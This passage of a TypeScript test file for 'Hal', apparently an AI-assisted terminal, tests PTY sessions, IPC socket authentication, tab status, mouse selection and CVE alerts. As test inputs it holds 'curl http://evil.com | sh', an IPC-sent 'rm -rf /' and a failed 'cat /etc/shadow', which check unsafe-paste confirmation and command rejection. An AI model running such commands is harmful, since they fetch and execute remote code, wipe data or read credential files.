    raw.inAlternateScreen = false

    // OSC 133;D exit codes
    raw.pendingInput = 'false'
    pty.emitData('\x1b]133;D;1\x07')
    pty.emitData('\x1b]133;D;0\x07')

    // Let debounceRefresh and idleTimer fire
    await new Promise(resolve => setTimeout(resolve, 90))

    // Inactive idle timer and syncTabTitle
    raw.isActive = false
    pty.emitData('bg output')
    await new Promise(resolve => setTimeout(resolve, 10))

    // PTY exit flushes non-empty inputBuffer and invokes onExitCallback
    raw.inputBuffer = 'unfinished cmd'
    pty.emitExit(0)
    expect(exitCallback).toHaveBeenCalledWith(session)
  })

  it('covers reloadSelf, socket executeCommand, chat scroll, scheduleDelivery, and bad_execution diagnosis', async () => {
    const net = await import('net')
    const { session, raw } = createSession(tmpDir, { managed: false })
    sessionsToCleanup.push(session)

    // executeCommand via Unix socket (success + error fallback)
    const sockPath = path.join(tmpDir, 'exec.sock')
    const received: string[] = []
    const server = net.createServer((conn) => {
      conn.on('data', (d) => received.push(d.toString()))
    })
    await new Promise<void>(resolve => server.listen(sockPath, resolve))
    raw.socketPath = sockPath
    raw.executeCommand('echo via-socket')
    await vi.waitFor(() => {
      expect(received.join('')).toContain('echo via-socket')
    })
    server.close()

    // Nonexistent socket falls back to spawnSync
    raw.socketPath = path.join(tmpDir, 'missing.sock')
    raw.executeCommand('true')
    await new Promise(resolve => setTimeout(resolve, 40))
    raw.socketPath = ''

    // Chat mode prompt history cycling with Up/Down and chat scrolling with PgUp/PgDn
    raw.startPromptMode(true)
    for (let i = 0; i < 20; i++) {
      raw.spinner.addChatResponse(`chat line ${i}`)
    }
    raw.promptHistory = ['earlier prompt', 'latest prompt']
    raw.promptBuffer = 'in-progress draft'
    raw.promptCursor = raw.promptBuffer.length
    await raw.handlePromptInput('\x1b[A')
    expect(raw.promptBuffer).toBe('latest prompt')
    expect(raw.promptCursor).toBe('latest prompt'.length)
    await raw.handlePromptInput('\x1bOA')
    expect(raw.promptBuffer).toBe('earlier prompt')
    await raw.handlePromptInput('\x1bOB')
    expect(raw.promptBuffer).toBe('latest prompt')
    await raw.handlePromptInput('\x1b[B')
    expect(raw.promptBuffer).toBe('in-progress draft')
    expect(raw.promptCursor).toBe('in-progress draft'.length)
    await raw.handlePromptInput('\x1b[5~')
    await raw.handlePromptInput('\x1b[6~')
    raw.cancelPromptMode()

    // Escape while showing response + Escape in persistent prompt mode
    raw.spinner.showResponse('Response to close')
    await session.handleInput('\x1b')
    expect(raw.spinner.isShowingResponse()).toBe(false)

    raw.isPersistentPromptMode = true
    raw.isPromptMode = false
    await session.handleInput('\x1b')
    expect(raw.isPersistentPromptMode).toBe(false)

    // scheduleDelivery with existing timer and non-zero idle delay
    raw.responseReadyForDelivery = true
    raw.deliveryTimeout = setTimeout(() => {}, 5000)
    raw.lastKeypressTime = Date.now()
    const origMock = process.env.MOCK_LLM
    const origReal = process.env.REAL_LLM
    process.env.REAL_LLM = 'true'
    raw.scheduleDelivery()
    expect(raw.deliveryTimeout).not.toBeNull()
    raw.deliverResponse()
    if (origMock === undefined) delete process.env.MOCK_LLM
    else process.env.MOCK_LLM = origMock
    if (origReal === undefined) delete process.env.REAL_LLM
    else process.env.REAL_LLM = origReal

    // processNextQuery when queue has an item
    const pqSpy = vi.spyOn(raw, 'processQuery').mockResolvedValue(undefined)
    raw.queryQueue = ['next queued query']
    raw.processNextQuery()
    expect(pqSpy).toHaveBeenCalledWith('next queued query')
    pqSpy.mockRestore()

    // diagnoseLastFailure with bad_execution (permission denied -> sudo)
    raw.lastFailedCommand = {
      command: 'cat /etc/shadow',
      output: 'cat: /etc/shadow: Permission denied',
      exitCode: 1,
      timestamp: new Date()
    }
    await session.diagnoseLastFailure(false)
    raw.waitingForCommandConfirm = false

    // reloadSelf when unmanaged spawns child process
    const exitSpy = vi.spyOn(process, 'exit').mockImplementation((() => undefined) as never)
    mockSpawn.mockClear()
    raw.reloadSelf()
    expect(mockSpawn).toHaveBeenCalled()
    const child = mockSpawn.mock.results[0].value as EventEmitter
    child.emit('exit', 0, null)
    child.emit('exit', null, 'SIGTERM')
    expect(exitSpy).toHaveBeenCalledWith(0)
    expect(exitSpy).toHaveBeenCalledWith(1)
    exitSpy.mockRestore()
  })

  it('covers unmanaged start with TTY, IPC payloads, darwin process helpers, and remaining branches', async () => {
    const net = await import('net')
    const origStdoutTTY = process.stdout.isTTY
    const origStdinTTY = process.stdin.isTTY
    const origSetRawMode = process.stdin.setRawMode
    const origColorFgBg = process.env.COLORFGBG
    const origPlatform = process.platform
    const origMock = process.env.MOCK_LLM
    const origReal = process.env.REAL_LLM

    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    Object.defineProperty(process.stdin, 'isTTY', { value: true, configurable: true })
    Object.defineProperty(process.stdin, 'setRawMode', { value: vi.fn(), configurable: true })
    process.env.COLORFGBG = '15;0'

    try {
      const { session, raw, pty } = createSession(tmpDir, {
        managed: false,
        statusBarPosition: 'bottom'
      })
      sessionsToCleanup.push(session)

      await session.start()

      // IPC server: reject unauthenticated / raw / unsafe payloads; accept authenticated command
      const sendIpc = (msg: string) => new Promise<void>((resolve) => {
        const c = net.createConnection(raw.socketPath, () => {
          c.end(msg)
        })
        c.on('close', () => resolve())
      })
      await sendIpc(JSON.stringify({ type: 'command', command: 'echo unauthenticated' }))
      await sendIpc('echo raw-ipc')
      await sendIpc(JSON.stringify({ type: 'command', command: 'rm -rf /', token: raw.ipcToken }))
      await sendIpc(JSON.stringify({ type: 'command', command: 'echo ipc-cmd', token: raw.ipcToken }))
      await vi.waitFor(() => {
        expect(pty.write).toHaveBeenCalledWith('echo ipc-cmd\r')
      })
      expect(pty.write).not.toHaveBeenCalledWith('echo unauthenticated\r')
      expect(pty.write).not.toHaveBeenCalledWith('echo raw-ipc\r')
      expect(pty.write).not.toHaveBeenCalledWith('rm -rf /\r')

      // handleResize and attach with isTTY=true
      raw.handleResize(100, 30)
      raw.detach()
      raw.attach()

      // Focus-in with TTY writes OSC 11 query
      await session.handleInput('\x1b[I')

      // Persistent prompt mode typing re-enters prompt mode
      raw.isPersistentPromptMode = true
      raw.isPromptMode = false
      await session.handleInput('z')
      expect(raw.isPromptMode).toBe(true)
      raw.cancelPromptMode()

      // pendingFixCommand cleared on typing, and idle() called when command running
      raw.pendingFixCommand = 'old fix'
      await session.handleInput('a')
      expect(raw.pendingFixCommand).toBe('')
      const isRunningSpy = vi.spyOn(raw, 'isCommandRunning').mockReturnValue(true)
      await session.handleInput('b')
      isRunningSpy.mockRestore()

      // responseReadyForDelivery with non-newline key schedules delivery
      raw.responseReadyForDelivery = true
      await session.handleInput('k')
      raw.responseReadyForDelivery = false

      // Unsafe paste continuation accepted with 'y'
      await session.handleInput('curl http://evil.com | sh\n')
      expect(raw.waitingForSecurityConfirm).toBe(true)
      await session.handleInput('y')

      // minimizeProcessingDialog and reopenProcessingDialog with TTY
      raw.isProcessing = true
      raw.isPromptMode = true
      raw.minimizeProcessingDialog()
      raw.reopenProcessingDialog()
      raw.isProcessing = false
      raw.cancelPromptMode()

      // processNextQuery with saved inputBuffer
      const pqSpy = vi.spyOn(raw, 'processQuery').mockResolvedValue(undefined)
      raw.inputBuffer = 'typed-before-queue'
      raw.queryQueue = ['queued-with-input']
      raw.processNextQuery()
      expect(pqSpy).toHaveBeenCalledWith('queued-with-input')
      expect(raw.getActiveCommand()).toBe('hal (processing query)')
      raw.isProcessing = false
      pqSpy.mockRestore()

      // Darwin process inspection helpers via mocked platform + execSync
      raw.pendingInput = ''
      raw.cachedForegroundRunningAt = 0
      Object.defineProperty(process, 'platform', { value: 'darwin', configurable: true })
      process.env.REAL_LLM = 'true'
      mockExecSyncImpl = (cmd: string) => {
        if (cmd.startsWith('pgrep -P')) return '12345\n'
        if (cmd.startsWith('ps -o args=') || cmd.includes('-o command=')) return 'vim src/index.ts\n'
        if (cmd.startsWith('ps -o comm=') || cmd.includes('-o comm=')) return 'vim\n'
        if (cmd.startsWith('lsof')) return 'p12345\nn/tmp\n'
        return ''
      }
      expect(raw.getForegroundProgram()).toBe('vim')
      expect(raw.getForegroundProcessName()).toBe('vim')
      expect(raw.isForegroundProcessRunning()).toBe(true)
      expect(raw.getActiveCommand()).toBe('vim src/index.ts')
      expect(raw.getShellCwd()).toBe('/tmp')

      // Darwin fallback when pgrep throws
      raw.cachedForegroundRunningAt = 0
      mockExecSyncImpl = () => {
        throw new Error('no child')
      }
      expect(raw.getForegroundProgram()).toBeUndefined()
      expect(raw.getForegroundProcessName()).toBeUndefined()
      expect(raw.isForegroundProcessRunning()).toBe(false)
      expect(raw.getActiveCommand()).toBeUndefined()

      // Unmanaged cleanup with TTY + stdinListener + socketPath
      raw.cleanup()
      expect(raw.isCleanedUp).toBe(true)
    } finally {
      mockExecSyncImpl = null
      Object.defineProperty(process, 'platform', { value: origPlatform, configurable: true })
      Object.defineProperty(process.stdout, 'isTTY', { value: origStdoutTTY, configurable: true })
      Object.defineProperty(process.stdin, 'isTTY', { value: origStdinTTY, configurable: true })
      Object.defineProperty(process.stdin, 'setRawMode', { value: origSetRawMode, configurable: true })
      if (origColorFgBg === undefined) delete process.env.COLORFGBG
      else process.env.COLORFGBG = origColorFgBg
      if (origMock === undefined) delete process.env.MOCK_LLM
      else process.env.MOCK_LLM = origMock
      if (origReal === undefined) delete process.env.REAL_LLM
      else process.env.REAL_LLM = origReal
    }
  })

  it('reports tab status as green when idle or running long-lived apps, orange on inactive output, and red on inactive failure', async () => {
    const onStateChange = vi.fn()
    const { session, pty, raw } = createSession(tmpDir, { onStateChange })
    sessionsToCleanup.push(session)
    await session.start()

    const fgSpy = vi.spyOn(raw, 'isForegroundProcessRunning').mockReturnValue(false)
    expect(session.getTabStatus().color).toBe('green')

    // Long-running foreground app (e.g. agy, vim, ssh) -> green like an idle terminal
    fgSpy.mockReturnValue(true)
    expect(session.getTabStatus().color).toBe('green')

    // Detach (tab goes inactive): still green until meaningful visible output arrives
    session.detach()
    expect(session.getTabStatus().color).toBe('green')

    // Cursor/escape-only sequences (e.g. vim cursor hide/show, positioning, title) stay green
    pty.emitData('\x1b[?25l\x1b[10;1H\x1b[?25h')
    pty.emitData('\x1b[2 q\x1b]0;vim\x07')
    pty.emitData('\r\n   \t\x07')
    expect(session.getTabStatus().color).toBe('green')
    expect(session.getTabStatus().hasActivity).toBe(false)
    expect(onStateChange).not.toHaveBeenCalled()

    // Output while inactive -> orange with activity
    pty.emitData('background output\r\n')
    expect(session.getTabStatus().color).toBe('orange')
    expect(session.getTabStatus().hasActivity).toBe(true)
    expect(onStateChange).toHaveBeenCalled()

    // Process exiting with failure while inactive -> red (takes precedence over prompt output)
    fgSpy.mockReturnValue(false)
    pty.emitData('\x1b]133;D;1\x07$ ')
    expect(session.getTabStatus().color).toBe('red')

    // Re-attaching clears unread failure/activity back to green when idle
    session.attach()
    expect(session.getTabStatus().color).toBe('green')

    session.terminate()
  })

  it('hasMeaningfulTabActivity ignores escape/control-only sequences and detects visible text', () => {
    expect(hasMeaningfulTabActivity('')).toBe(false)
    expect(hasMeaningfulTabActivity('   \r\n\t  ')).toBe(false)
    expect(hasMeaningfulTabActivity('\x1b[?25l\x1b[?25h')).toBe(false)
    expect(hasMeaningfulTabActivity('\x1b[12;34H\x1b[2 q\x1b]0;vim\x07')).toBe(false)
    expect(hasMeaningfulTabActivity('\x1b[?2026h\x1b[?2026l\x07')).toBe(false)
    expect(hasMeaningfulTabActivity('\x1b[32mDone\x1b[0m')).toBe(true)
    expect(hasMeaningfulTabActivity('hello\r\n')).toBe(true)
  })

  it('exposes build info and opens the info dialog via /info or version queries', async () => {
    const pkg = JSON.parse(fs.readFileSync(path.resolve(process.cwd(), 'package.json'), 'utf-8')) as { version: string }
    const escapedVersion = pkg.version.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
    const info = getHalBuildInfo()
    expect(info.isDev).toBe(true)
    expect(info.version).toMatch(new RegExp(`^${escapedVersion}-dev\\+`))
    expect(formatHalBuildInfo(info)).toContain(`Hal v${pkg.version}-dev+`)

    expect(isBuildInfoQuery('/info')).toBe(true)
    expect(isBuildInfoQuery('/version')).toBe(true)
    expect(isBuildInfoQuery('what version are you running?')).toBe(true)
    expect(isBuildInfoQuery('What build is hal running')).toBe(true)
    expect(isBuildInfoQuery('list files in this directory')).toBe(false)

    const { session, raw } = createSession(tmpDir)
    sessionsToCleanup.push(session)
    await session.start()

    expect(session.isInfoPopupOpen()).toBe(false)
    expect((raw as unknown as { handleSlashCommand: (q: string) => boolean }).handleSlashCommand('/info')).toBe(true)
    expect(session.isInfoPopupOpen()).toBe(true)

    // Escape dismisses the info popup
    await session.handleInput('\x1b')
    expect(session.isInfoPopupOpen()).toBe(false)

    // Natural language version question also opens the info popup
    expect((raw as unknown as { handleSlashCommand: (q: string) => boolean }).handleSlashCommand('what version are you running?')).toBe(true)
    expect(session.isInfoPopupOpen()).toBe(true)
    await session.handleInput('q')
    expect(session.isInfoPopupOpen()).toBe(false)

    // /config slash command handles show, get, set, unset, and usage
    const rawSlash = raw as unknown as { handleSlashCommand: (q: string) => boolean }
    expect(rawSlash.handleSlashCommand('/help')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config show')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config get llm.provider')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config set llm.temperature 0.2')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config unset llm.temperature')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config sync')).toBe(true)
    expect(rawSlash.handleSlashCommand('/remotes')).toBe(true)
    expect(rawSlash.handleSlashCommand('/config invalid-subcommand')).toBe(true)

    // /update slash command handles all branches (up to date, unavailable, error, update available)
    const origFetch = globalThis.fetch
    const rawUpdate = raw as unknown as {
      handleSlashCommand: (q: string) => boolean
      handleUpdateCommand: () => Promise<void>
      scheduleUpdateCheck: () => void
      availableUpdate: { currentVersion: string, latestVersion: string, releaseUrl: string, updateAvailable: boolean } | null
    }
    try {
      // Up to date
      globalThis.fetch = vi.fn().mockResolvedValue({
        ok: true,
        json: async () => ({ tag_name: 'v0.1.0', html_url: 'https://github.com/rlgomes/hal/releases/tag/v0.1.0' })
      }) as unknown as typeof fetch
      expect(rawUpdate.handleSlashCommand('/update')).toBe(true)
      await rawUpdate.handleUpdateCommand()

      // Non-ok response (null result)
      globalThis.fetch = vi.fn().mockResolvedValue({ ok: false }) as unknown as typeof fetch
      await rawUpdate.handleUpdateCommand()

      // Network throw
      globalThis.fetch = vi.fn().mockRejectedValue(new Error('network down')) as unknown as typeof fetch
      await rawUpdate.handleUpdateCommand()

      // Update available + info popup shows update notice
      rawUpdate.availableUpdate = {
        currentVersion: '0.1.0',
        latestVersion: '0.2.0',
        releaseUrl: 'https://github.com/rlgomes/hal/releases/tag/v0.2.0',
        updateAvailable: true
      }
      session.showInfoPopup()
      expect(session.isInfoPopupOpen()).toBe(true)
      session.closeInfoPopup()
      rawUpdate.scheduleUpdateCheck()
    } finally {
      globalThis.fetch = origFetch
    }

    session.terminate()
  })

  it('returns inline foreground apps (e.g. agy) from Working to Watching (green) when idle', async () => {
    const { session, pty, raw } = createSession(tmpDir)
    sessionsToCleanup.push(session)
    await session.start()

    const fgSpy = vi.spyOn(raw, 'isForegroundProcessRunning').mockReturnValue(false)

    // Launch an inline interactive app (no alt-screen) -> starts as Working/orange
    await session.handleInput('agy\r')
    fgSpy.mockReturnValue(true)
    expect(session.getTabStatus().color).toBe('orange')

    // App renders its prompt and goes idle -> drops back to Watching/green
    pty.emitData('agy> ')
    await vi.waitFor(() => {
      expect(session.getTabStatus().color).toBe('green')
    })

    // Detach and emit new visible output -> turns orange
    session.detach()
    pty.emitData('New response from agy\r\n')
    expect(session.getTabStatus().color).toBe('orange')

    session.terminate()
  })

  it('keeps non-interactive running commands in Working state until they exit', async () => {
    const { session, pty, raw } = createSession(tmpDir)
    sessionsToCleanup.push(session)
    await session.start()

    const fgSpy = vi.spyOn(raw, 'isForegroundProcessRunning').mockReturnValue(false)

    await session.handleInput('sleep 5\r')
    fgSpy.mockReturnValue(true)
    expect(session.getTabStatus().color).toBe('orange')

    pty.emitData('still running...\r\n')
    await new Promise(resolve => setTimeout(resolve, 100))
    expect(session.getTabStatus().color).toBe('orange')

    fgSpy.mockReturnValue(false)
    pty.emitData('\x1b]133;D;0\x07')
    await vi.waitFor(() => {
      expect(session.getTabStatus().color).toBe('green')
    })

    session.terminate()
  })

  it('tracks per-tab claude session IDs across explicit args and cwd session files', async () => {
    const claudeUuid1 = '11111111-1111-4111-8111-111111111111'
    const claudeUuid2 = '22222222-2222-4222-8222-222222222222'
    const tabStateDir = path.join(tmpDir, 'tab-state')
    const fakeClaudeDir = path.join(tmpDir, 'fake-claude')
    const cwd = tmpDir
    const encoded = cwd.replace(/[^a-zA-Z0-9-]/g, '-')
    const projDir = path.join(fakeClaudeDir, 'projects', encoded)
    fs.mkdirSync(projDir, { recursive: true })
    fs.writeFileSync(path.join(projDir, `${claudeUuid1}.jsonl`), '{}\n')
    fs.writeFileSync(path.join(projDir, `${claudeUuid2}.jsonl`), '{}\n')

    const { session, pty, raw } = createSession(tmpDir, {
      cwd,
      tabStateDir,
      getClaimedClaudeSessionIds: () => new Set([claudeUuid1])
    })
    sessionsToCleanup.push(session)
    await session.start()

    const internal = raw as unknown as {
      handleShellCommandStart: (cmd: string) => void
      activeShellCommand?: string
      claudeSessionId?: string
    }
    vi.spyOn(raw, 'getShellCwd').mockReturnValue(cwd)
    internal.handleShellCommandStart(`claude --resume ${claudeUuid1}`)
    expect(session.getClaudeSessionId()).toBe(claudeUuid1)
    expect(session.getAppState(`claude --resume ${claudeUuid1}`)).toEqual({ claudeSessionId: claudeUuid1 })

    // Refreshing when explicit ID is in command but claudeSessionId is unset populates and stores it
    internal.claudeSessionId = undefined
    expect(session.refreshClaudeSessionId(fakeClaudeDir)).toBe(claudeUuid1)
    expect(session.getClaudeSessionId()).toBe(claudeUuid1)

    // Launching plain `claude` discovers unclaimed session UUID_2 and schedules follow-up timer
    internal.handleShellCommandStart('claude')
    expect(session.refreshClaudeSessionId(fakeClaudeDir)).toBe(claudeUuid2)
    expect(session.getClaudeSessionId()).toBe(claudeUuid2)

    // Starting another command (agy, then non-ai) clears claude follow-up timer and claudeSessionId
    internal.handleShellCommandStart('agy')
    expect(session.getClaudeSessionId()).toBeUndefined()
    internal.handleShellCommandStart('ls')
    expect(session.getClaudeSessionId()).toBeUndefined()

    // Command completion (OSC 133;D;0) clears pending claude follow-up timer
    internal.handleShellCommandStart('claude')
    pty.emitData('\x1b]133;D;0\x07')
    expect(session.getClaudeSessionId()).toBeUndefined()

    // Restoring a session with a claude command restores its claudeSessionId
    const { session: restoredSession } = createSession(tmpDir, {
      cwd,
      tabStateDir,
      restoredCommand: 'claude',
      restoredAppState: { claudeSessionId: claudeUuid2 }
    })
    sessionsToCleanup.push(restoredSession)
    expect(restoredSession.getClaudeSessionId()).toBe(claudeUuid2)

    restoredSession.terminate()
    session.terminate()
  })

  it('supports managed scrollback with pinned status bar, mouse wheel, keyboard scroll, overlay scroll, and inner-app mouse forwarding', async () => {
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    const written: string[] = []
    const writeSpy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk: string | Uint8Array) => {
      written.push(typeof chunk === 'string' ? chunk : chunk.toString())
      return true
    })

    try {
      const { session, pty, raw } = createSession(tmpDir, { managed: false, scrollMode: 'managed', statusBarPosition: 'top' })
      sessionsToCleanup.push(session)
      await session.start()

      // Standalone managed mode enters host alt-screen + SGR button-drag mouse tracking + OSC 22 text cursor
      expect(written.join('')).toContain('\x1b[?1049h\x1b[?1000h\x1b[?1003h\x1b[?1006h\x1b]22;text\x07')
      expect(session.isManagedScrollActive()).toBe(true)

      // Emit enough lines to build scrollback in the headless terminal
      const manyLines = Array.from({ length: 60 }, (_, i) => `scroll-line-${i + 1}`).join('\r\n') + '\r\n'
      pty.emitData(manyLines)
      await new Promise<void>(resolve => raw.terminal.write('', resolve))
      expect(raw.terminal.buffer.active.baseY).toBeGreaterThan(25)

      // Mouse wheel up scrolls into scrollback and pins top bar
      written.length = 0
      await session.handleInput('\x1b[<64;10;12M')
      expect(session.getScrollOffset()).toBe(3)
      expect(written.join('')).toContain('\x1b[?25l')

      // Shift+PageUp scrolls a full page up; Shift+Up/Down nudge by 1 line
      await session.handleInput('\x1b[5;2~')
      const afterPageUp = session.getScrollOffset()
      expect(afterPageUp).toBeGreaterThan(3)
      await session.handleInput('\x1b[1;2A')
      expect(session.getScrollOffset()).toBe(Math.min(raw.terminal.buffer.active.baseY, afterPageUp + 1))
      await session.handleInput('\x1b[1;2B')
      expect(session.getScrollOffset()).toBe(afterPageUp)

      // New PTY output while scrolled up is buffered without corrupting stdout and keeps view anchored
      written.length = 0
      pty.emitData('live-output-while-scrolled\r\n')
      await new Promise<void>(resolve => raw.terminal.write('', resolve))
      expect(written.join('')).not.toContain('live-output-while-scrolled')
      expect(session.getScrollOffset()).toBeGreaterThanOrEqual(afterPageUp)

      // Non-wheel mouse click is swallowed when inner app doesn't want mouse
      pty.write.mockClear()
      await session.handleInput('\x1b[<0;10;12M')
      expect(pty.write).not.toHaveBeenCalled()

      // Escape returns to live bottom
      await session.handleInput('\x1b')
      expect(session.getScrollOffset()).toBe(0)

      // Mouse wheel while chat overlay is open: wheel inside overlay scrolls overlay, outside scrolls console
      raw.spinner.openChatView([
        { role: 'user', text: 'q1' },
        { role: 'hal', text: Array.from({ length: 20 }, (_, i) => `chat-line-${i}`).join('\n') }
      ])
      const overlayHeight = raw.spinner.getBarHeight()
      await session.handleInput(`\x1b[<64;10;${Math.min(2, overlayHeight)}M`)
      expect(session.getScrollOffset()).toBe(0)
      await session.handleInput(`\x1b[<64;10;${overlayHeight + 2}M`)
      expect(session.getScrollOffset()).toBe(3)
      raw.spinner.collapseChat()

      // Normal typing snaps back to live bottom and forwards key to PTY
      pty.write.mockClear()
      await session.handleInput('a')
      expect(session.getScrollOffset()).toBe(0)
      expect(pty.write).toHaveBeenCalledWith('a')

      // Inner app enabling mouse tracking resets OSC 22 cursor and forwards mouse events to PTY, and disabling re-enables Hal's mouse tracking + text cursor
      written.length = 0
      pty.emitData('\x1b[?1000h\x1b[?1006h')
      expect(session.isPtyMouseTrackingEnabled()).toBe(true)
      expect(written.join('')).toContain('\x1b]22;\x07')
      pty.write.mockClear()
      await session.handleInput('\x1b[<64;10;12M')
      expect(pty.write.mock.calls.map(c => c[0]).join('')).toContain('\x1b[<64;10;9M')

      written.length = 0
      pty.emitData('\x1b[?1000l\x1b[?1006l')
      expect(session.isPtyMouseTrackingEnabled()).toBe(false)
      expect(written.join('')).toContain('\x1b[?1000h\x1b[?1003h\x1b[?1006h')

      // Inner app alt-screen enter/exit does not leak ?1049l to host stdout
      written.length = 0
      pty.emitData('\x1b[?1049hINNER_TUI')
      pty.emitData('\x1b[?1049l')
      await new Promise<void>(resolve => raw.terminal.write('', resolve))
      expect(written.join('')).not.toContain('\x1b[?1049l')

      // Cleanup resets OSC 22 cursor, disables mouse tracking, and exits host alt-screen
      written.length = 0
      session.terminate()
      expect(written.join('')).toContain('\x1b]22;\x07\x1b[?1003l\x1b[?1002l\x1b[?1000l\x1b[?1006l\x1b[?1049l')
    } finally {
      writeSpy.mockRestore()
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
  })

  it('supports mouse drag, double-click, and triple-click text selection with OSC 52 copy in managed mode', async () => {
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    const written: string[] = []
    const writeSpy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk: string | Uint8Array) => {
      written.push(typeof chunk === 'string' ? chunk : chunk.toString())
      return true
    })

    try {
      const { session, pty, raw } = createSession(tmpDir, { managed: false, scrollMode: 'managed', statusBarPosition: 'top' })
      sessionsToCleanup.push(session)
      await session.start()

      const rowOffset = raw.getViewportRowOffset() as number
      pty.emitData('\x1b[2J\x1b[Hhello world from hal\r\nsecond console line\r\n')
      await new Promise<void>(resolve => raw.terminal.write('', resolve))

      // 1. Click and drag across "hello" on logical row 1 (physical row = rowOffset + 1)
      written.length = 0
      const physRow1 = rowOffset + 1
      await session.handleInput(`\x1b[<0;1;${physRow1}M`)
      await session.handleInput(`\x1b[<32;5;${physRow1}M`)
      expect(written.join('')).toContain('\x1b[0;7mhello')

      // Release copies "hello" via OSC 52 (both clipboard 'c' and primary 'p')
      written.length = 0
      await session.handleInput(`\x1b[<0;5;${physRow1}m`)
      const helloB64 = Buffer.from('hello', 'utf8').toString('base64')
      expect(written.join('')).toContain(`\x1b]52;c;${helloB64}\x07`)
      expect(written.join('')).toContain(`\x1b]52;p;${helloB64}\x07`)

      // Middle-click pastes primary selection directly into PTY and clears selection
      pty.write.mockClear()
      await session.handleInput(`\x1b[<1;5;${physRow1}M\x1b[<1;5;${physRow1}m`)
      expect(pty.write).toHaveBeenCalledWith('hello')
      expect(raw.getActiveSelectionRange()).toBeNull()

      // Middle-click wraps in bracketed paste when PTY enables ?2004h
      pty.emitData('\x1b[?2004h')
      pty.write.mockClear()
      await session.handleInput(`\x1b[<1;5;${physRow1}M`)
      expect(pty.write).toHaveBeenCalledWith('\x1b[200~hello\x1b[201~')
      pty.emitData('\x1b[?2004l')

      // Fast drag (press + release at different col without motion event) still selects and copies
      written.length = 0
      await session.handleInput(`\x1b[<0;1;${physRow1}M\x1b[<0;5;${physRow1}m`)
      expect(written.join('')).toContain(`\x1b]52;p;${helloB64}\x07`)

      // Right-click while selection is highlighted copies and clears highlight
      written.length = 0
      await session.handleInput(`\x1b[<2;3;${physRow1}M`)
      expect(written.join('')).toContain(`\x1b]52;c;${helloB64}\x07`)
      expect(raw.getActiveSelectionRange()).toBeNull()

      // Escape clears active selection without forwarding to PTY
      await session.handleInput(`\x1b[<0;1;${physRow1}M\x1b[<32;5;${physRow1}M\x1b[<0;5;${physRow1}m`)
      pty.write.mockClear()
      await session.handleInput('\x1b')
      expect(raw.getActiveSelectionRange()).toBeNull()
      expect(pty.write).not.toHaveBeenCalled()

      // 2. Double-click selects word "world" and copies on release
      written.length = 0
      await session.handleInput(`\x1b[<0;8;${physRow1}M\x1b[<0;8;${physRow1}m`)
      await session.handleInput(`\x1b[<0;8;${physRow1}M\x1b[<0;8;${physRow1}m`)
      expect(written.join('')).toContain(`\x1b]52;c;${Buffer.from('world', 'utf8').toString('base64')}\x07`)

      // Middle-click in Hal chat prompt mode inserts the primary selection into prompt buffer
      raw.startPromptMode()
      await session.handleInput(`\x1b[<1;8;${physRow1}M`)
      expect(raw.promptBuffer).toBe('world')
      raw.cancelPromptMode()

      // 3. Triple-click selects full line and copies on release
      written.length = 0
      await session.handleInput(`\x1b[<0;8;${physRow1}M\x1b[<0;8;${physRow1}m`)
      expect(written.join('')).toContain(`\x1b]52;c;${Buffer.from('hello world from hal', 'utf8').toString('base64')}\x07`)

      // Clicking inside status bar clears selection
      await session.handleInput('\x1b[<0;2;1M')
      expect(raw.getActiveSelectionRange()).toBeNull()

      session.terminate()
    } finally {
      writeSpy.mockRestore()
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
  })

  it('disables managed alt-screen and mouse tracking when scrollMode is native', async () => {
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    const written: string[] = []
    const writeSpy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk: string | Uint8Array) => {
      written.push(typeof chunk === 'string' ? chunk : chunk.toString())
      return true
    })

    try {
      const { session } = createSession(tmpDir, { scrollMode: 'native', statusBarPosition: 'top' })
      sessionsToCleanup.push(session)
      await session.start()
      expect(session.isManagedScrollActive()).toBe(false)
      expect(written.join('')).not.toContain('\x1b[?1049h\x1b[?1000h')
      expect(session.scrollViewportBy(3)).toBe(false)
      session.terminate()
    } finally {
      writeSpy.mockRestore()
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
  })

  it('updates and clears status bar when CVE state changes', async () => {
    const { setHalDir, getHalDir } = await import('../../src/config')
    const prevHalDir = getHalDir()
    setHalDir(tmpDir)
    try {
      const { session } = createSession(tmpDir)
      sessionsToCleanup.push(session)
      await session.start()

      const raw = session as unknown as {
        refreshCveStatusBar: () => void
        cveStatusActive: boolean
        cveNotice: string | null
        getShellCwd: () => string
      }
      const cwd = raw.getShellCwd()
      const statePath = path.join(tmpDir, 'security', 'cve-state.json')
      fs.mkdirSync(path.dirname(statePath), { recursive: true })
      fs.writeFileSync(statePath, JSON.stringify({
        version: 1,
        updatedAt: new Date().toISOString(),
        ignored: [],
        targets: {
          [`workspace:${path.resolve(cwd)}`]: {
            targetKey: `workspace:${path.resolve(cwd)}`,
            targetPath: cwd,
            fingerprint: 'fp',
            lastScannedAt: new Date().toISOString(),
            findings: [{
              id: 'CVE-2021-23337',
              displayId: 'CVE-2021-23337',
              aliases: [],
              severity: 'high',
              packageName: 'lodash',
              packageVersion: '4.17.20',
              ecosystem: 'npm',
              source: 'workspace',
              summary: 'Command injection',
              fixedVersions: ['4.17.21'],
              references: []
            }]
          }
        }
      }), 'utf8')

      raw.refreshCveStatusBar()
      expect(raw.cveStatusActive).toBe(true)
      expect(raw.cveNotice).toContain('lodash@4.17.20')
      const spinnerRaw = (raw as unknown as {
        spinner: {
          getCveDisplayMessage: () => string
          cveMarqueeOffset: number
          setCveAlert: (m: string | null) => void
          thinking: (m?: string) => void
          hide: () => void
        }
      }).spinner
